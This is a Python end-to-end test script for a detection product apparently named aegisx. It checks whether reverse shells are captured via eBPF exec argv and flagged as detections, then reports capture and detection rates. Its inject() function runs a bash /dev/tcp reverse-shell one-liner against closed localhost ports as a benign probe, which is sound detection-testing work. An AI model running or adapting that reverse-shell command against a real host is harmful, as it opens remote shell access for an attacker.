"""End-to-end: do short-lived reverse-shell-shaped processes now get DETECTED via
the in-kernel exec argv path? Each benign probe runs a reverse-shell-shaped command
to a closed localhost port (instant connection-refused — the repo's own measurement
method; no shell, no egress), with a unique port as marker. We then check, per probe,
whether its exec_observed event exists with argv (capture) and whether a Detection
references that event (detection), and whether the detection came via the kernel
argv path (reason mentions "in-kernel argv")."""
import asyncio
import subprocess
import sys
import time
from datetime import UTC, datetime, timedelta

from sqlalchemy import select

from aegisx_api.config import get_settings
from aegisx_api.db.session import create_engine, create_session_factory
from aegisx_api.models.detection import Detection
from aegisx_api.models.event import Event

BASE_PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 28000


def inject(n: int) -> list[int]:
    ports = []
    for i in range(n):
        port = BASE_PORT + i
        ports.append(port)
        # Reverse-shell shape to a closed localhost port: refused instantly, benign.
        subprocess.run(  # noqa: S602,S603 - benign fixture, closed loopback port
            ["bash", "-c", f"bash -i >& /dev/tcp/127.0.0.1/{port} 0>&1"],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=5,
        )
    return ports


async def _gather(factory, since):
    async with factory() as session:
        events = (
            await session.execute(
                select(Event.id, Event.data)
                .where(Event.event_type == "process.exec_observed")
                .where(Event.source == "process_ebpf")
                .where(Event.ingested_at >= since)
                .limit(40000)
            )
        ).all()
        dets = (
            await session.execute(
                select(Detection.source_event_id, Detection.rule_id, Detection.reason)
                .where(Detection.timestamp >= since)
                .limit(40000)
            )
        ).all()
    return events, dets


async def main() -> None:
    n = int(sys.argv[1]) if len(sys.argv) > 1 else 60
    engine = create_engine(get_settings())
    factory = create_session_factory(engine)
    since = datetime.now(UTC) - timedelta(seconds=5)
    ports = inject(n)
    tokens = {p: f"/127.0.0.1/{p}" for p in ports}
    print(f"injected {n} reverse-shell-shaped probes (ports {ports[0]}..{ports[-1]})", flush=True)

    captured = detected = via_kernel = 0
    deadline = time.monotonic() + 180
    last = -1
    stable = 0
    while time.monotonic() < deadline:
        events, dets = await _gather(factory, since)
        ev_by_port = {}
        for ev_id, data in events:
            cl = " ".join(data.get("command_line") or [])
            for p, tok in tokens.items():
                if tok in cl:
                    ev_by_port[p] = ev_id
        det_by_event = {}
        for src_id, rule_id, reason in dets:
            det_by_event.setdefault(src_id, []).append((rule_id, reason))
        captured = len(ev_by_port)
        detected = sum(1 for p in ports if ev_by_port.get(p) in det_by_event)
        via_kernel = sum(
            1 for p in ports
            if ev_by_port.get(p) in det_by_event
            and any("in-kernel argv" in r for _, r in det_by_event[ev_by_port[p]])
        )
        if detected >= n:
            break
        if detected == last:
            stable += 1
            if stable >= 8:
                break
        else:
            stable, last = 0, detected
        await asyncio.sleep(3)

    print("\n=== short-lived reverse-shell detection via in-kernel argv ===")
    print(f"probes injected:              {n}")
    print(f"argv captured (exec_observed): {captured}/{n} = {captured/n:.3f}")
    print(f"DETECTED (a Detection fired):  {detected}/{n} = {detected/n:.3f}")
    print(f"  of which via kernel argv path: {via_kernel}/{detected}" if detected else "")
    await engine.dispose()


asyncio.run(main())
